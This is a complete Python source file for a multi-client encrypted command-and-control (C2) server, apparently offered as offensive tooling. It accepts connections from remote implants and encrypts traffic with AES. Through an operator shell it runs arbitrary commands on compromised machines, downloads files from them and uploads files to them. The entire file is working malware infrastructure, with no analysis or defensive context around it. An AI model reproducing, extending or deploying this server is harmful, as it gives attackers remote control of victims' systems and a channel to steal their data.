import socket
import argparse
import json
import base64
import os
import threading
import hashlib
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad, unpad
from datetime import datetime

class ClientSession:
    def __init__(self, conn, addr, session_id, key):
        self.conn = conn
        self.addr = addr
        self.session_id = session_id
        self.key = key
        self.connected_at = datetime.now()
        self.lock = threading.Lock()

    def encrypt(self, data):
        rand_bytes = get_random_bytes(16)
        cipher = AES.new(self.key, AES.MODE_CBC, rand_bytes)
        encrypted = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
        return base64.b64encode(rand_bytes + encrypted).decode('utf-8')

    def decrypt(self, data):
        raw = base64.b64decode(data)
        rand_bytes = raw[:16]
        encrypted = raw[16:]
        cipher = AES.new(self.key, AES.MODE_CBC, rand_bytes)
        decrypted = unpad(cipher.decrypt(encrypted), AES.block_size)
        return decrypted.decode('utf-8')

    def send_encrypted(self, data):
        with self.lock:
            try:
                json_data = json.dumps(data)
                encrypted = self.encrypt(json_data)
                self.conn.send(encrypted.encode('utf-8') + b'\n')
                return True
            except Exception as e:
                print(f"Send error to {self.session_id}: {e}")
                return False

    def recv_encrypted(self):
        try:
            buffer = b""
            while b'\n' not in buffer:
                chunk = self.conn.recv(4096)
                if not chunk:
                    return None
                buffer += chunk

            encrypted_data = buffer.split(b'\n')[0].decode('utf-8')
            decrypted = self.decrypt(encrypted_data)
            return json.loads(decrypted)
        except Exception as e:
            print(f"Receive error from {self.session_id}: {e}")
            return None

    def close(self):
        try:
            self.conn.close()
        except:
            pass

class MultiClient2Server:
    def __init__(self, ip, port, password):
        self.ip = ip
        self.port = port
        self.key = hashlib.sha256(password.encode()).digest()
        self.socket = None
        self.sessions = {}
        self.session_counter = 0
        self.active_session = None
        self.running = True
        self.lock = threading.Lock()

    def accept_clients(self):
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.socket.bind((self.ip, self.port))
        self.socket.listen(5)
        print(f"Server listening on {self.ip}:{self.port}")

        while self.running:
            try:
                self.socket.settimeout(1.0)
                try:
                    conn, addr = self.socket.accept()
                except socket.timeout:
                    continue

                with self.lock:
                    self.session_counter += 1
                    session_id = self.session_counter
                    session = ClientSession(conn, addr, session_id, self.key)
                    self.sessions[session_id] = session

                print(f"\nNew connection from {addr[0]}:{addr[1]} - Session ID: {session_id}")

                if self.active_session is None:
                    self.active_session = session_id
                    print(f"Auto-selected session {session_id} as active")
            except Exception as e:
                if self.running:
                    print(f"Accept error: {e}")

    def send_command(self, session, command, data):
        command_data = {'command': command, 'data': data}

        if not session.send_encrypted(command_data):
            return None

        response = session.recv_encrypted()
        return response

    def execute_on_session(self, session_id, cmd):
        session = self.sessions.get(session_id)
        if not session:
            print(f"Session {session_id} not found")
            return

        response = self.send_command(session, 'execute', cmd)
        if response:
            print(response.get('result', 'No output'))
        else:
            print(f"Command failed or connection lost")
            self.cleanup_session(session_id)

    def download_file(self, session_id, remote_path, local_path):
        session = self.sessions.get(session_id)
        if not session:
            print(f"Session {session_id} not found")
            return

        print(f"Downloading {remote_path}...")
        response = self.send_command(session, 'download', remote_path)

        if response and response.get('status') == 'success':
            try:
                file_data = base64.b64decode(response['result'])
                with open(local_path, 'wb') as f:
                    f.write(file_data)
                print(f"File saved to {local_path}")
            except Exception as e:
                print(f"Error saving file: {e}")
        else:
            print(f"Download failed: {response.get('result', 'Unknown error') if response else 'No response'}")

    def upload_file(self, session_id, local_path, remote_path):
        session = self.sessions.get(session_id)
        if not session:
            print(f"Session {session_id} not found")
            return
        
        try:
            print(f"Uploading {local_path}...")
            with open(local_path, 'rb') as f:
                file_data = f.read()
            
            content_b64 = base64.b64encode(file_data).decode('utf-8')
            upload_data = {'filepath': remote_path, 'content': content_b64}
            
            response = self.send_command(session, 'upload', upload_data)
            if response:
                print(response.get('result', 'Upload completed'))
        except Exception as e:
            print(f"Error uploading file: {e}")
            
    def change_directory(self, session_id, path):
        session = self.sessions.get(session_id)
        if not session:
            print(f"Session {session_id} not found")
            return
        
        response = self.send_command(session, 'cd', path)
        if response:
            print(response.get('result', 'Directory changed'))
            
    def cleanup_session(self, session_id):
        with self.lock:
            if session_id in self.sessions:
                self.sessions[session_id].close()
                del self.sessions[session_id]
                print(f"\nSession {session_id} removed")
                
                if self.active_session == session_id:
                    self.active_session = None
                    if self.sessions:
                        self.active_session = list(self.sessions.keys())[0]
                        print(f"Switched to session {self.active_session}")
                        
    def list_sessions(self):
        if not self.sessions:
            print("No active sessions")
            return
        
        print("\nActive sessions:")
        print(f"{'ID':<5} {'IP':<15} {'Port':<7} {'Connected At':<20} {'Active'}")
        print("-" * 60)
        for sid, session in self.sessions.items():
            active_marker = "*" if sid == self.active_session else " "
            print(f"{sid:<5} {session.addr[0]:<15} {session.addr[1]:<7} {session.connected_at.strftime('%Y-%m-%d %H:%M:%S'):<20} {active_marker}")
        print()
        
    def commands(self):
        print("Commands:")
        print("  sessions                           - List all active sessions")
        print("  session <id>                       - Switch to session")
        print("  kill <id>                          - Terminate specific session")
        print("  cd <path>                          - Change directory on active session")
        print("  download <remote> <local>          - Download file from active session")
        print("  upload <local> <remote>            - Upload file to active session")
        print("  <any command>                      - Execute on active session")
        print("  help                               - Show this command template")
        print("  exit                               - Shutdown server\n")
        
    def shell(self):
        print("\n[+] Multi-Client C2 Server")
        self.commands()
        
        while self.running:
            try:
                if self.active_session:
                    session = self.sessions.get(self.active_session)
                    if session:
                        prompt = f"[{self.active_session} - {session.addr[0]}:{session.addr[1]}]> "
                    else:
                        prompt = "[No Session]> "
                else:
                    prompt = "[No Session]> "
                
                cmd = input(prompt).strip()
                
                if not cmd:
                    continue
                
                if cmd == 'exit':
                    print("Shutting down server...")
                    self.running = False
                    break
                
                elif cmd == 'help':
                    self.commands()
                    continue
                
                elif cmd == 'sessions':
                    self.list_sessions()
                    
                elif cmd.startswith('session '):
                    try:
                        session_id = int(cmd.split()[1])
                        if session_id in self.sessions:
                            self.active_session = session_id
                            print(f"Switched to session {session_id}")
                        else:
                            print(f"Session {session_id} not found")
                    except (ValueError, IndexError):
                        print("Usage: session <id>")
                        
                elif cmd.startswith('kill '):
                    try:
                        session_id = int(cmd.split()[1])
                        if session_id in self.sessions:
                            self.send_command(self.sessions[session_id], 'exit', '')
                            self.cleanup_session(session_id)
                            print(f"Session {session_id} terminated")
                        else:
                            print(f"Session {session_id} not found")
                    except (ValueError, IndexError):
                        print("Usage: kill <id>")
                        
                elif not self.active_session:
                    print("No active session. use 'session <id> to select one")
                    
                elif cmd.startswith('cd '):
                    path = cmd[3:].strip()
                    self.change_directory(self.active_session, path)
                    
                elif cmd.startswith('download '):
                    parts = cmd.split()
                    if len(parts) == 3:
                        remote_path = parts[1]
                        local_path = parts[2]
                        self.download_file(self.active_session, remote_path, local_path)
                    else:
                        print("Usage: downlaod <remote_path> <local_path>")
                
                elif cmd.startswith('upload '):
                    parts = cmd.split()
                    if len(parts) == 3:
                        local_path = parts[1]
                        remote_path = parts[2]
                        self.upload_file(self.active_session, local_path, remote_path)
                    else:
                        print("Usage: upload <local_path> <remote_path>")
                
                else:
                    self.execute_on_session(self.active_session, cmd)
                    
            except KeyboardInterrupt:
                print("\nUse 'exit' to shutdown server")
            except Exception as e:
                print(f"Error: {e}")
                
    def run(self):
        try:
            listener_thread = threading.Thread(target=self.accept_clients, daemon=True)
            listener_thread.start()
            
            self.shell()
        except Exception as e:
            print(f"Server error: {e}")
        finally:
            self.running = False
            for session in list(self.sessions.values()):
                session.close()
            if self.socket:
                self.socket.close()
            print("Server shutdown complete")
            
def main():
    parser = argparse.ArgumentParser(description="Multi-Client Encrypted C2 Server")
    parser.add_argument("--ip", default="0.0.0.0", help="IP server will listen on")
    parser.add_argument("--port", required=True, type=int, help="Port server will listen on")
    parser.add_argument("--password", default="default_password_change_me", help="Encryption password")
    args = parser.parse_args()
    
    server = MultiClient2Server(args.ip, args.port, args.password)
    server.run()
    
if __name__ == "__main__":
    main()
        
        
            
    
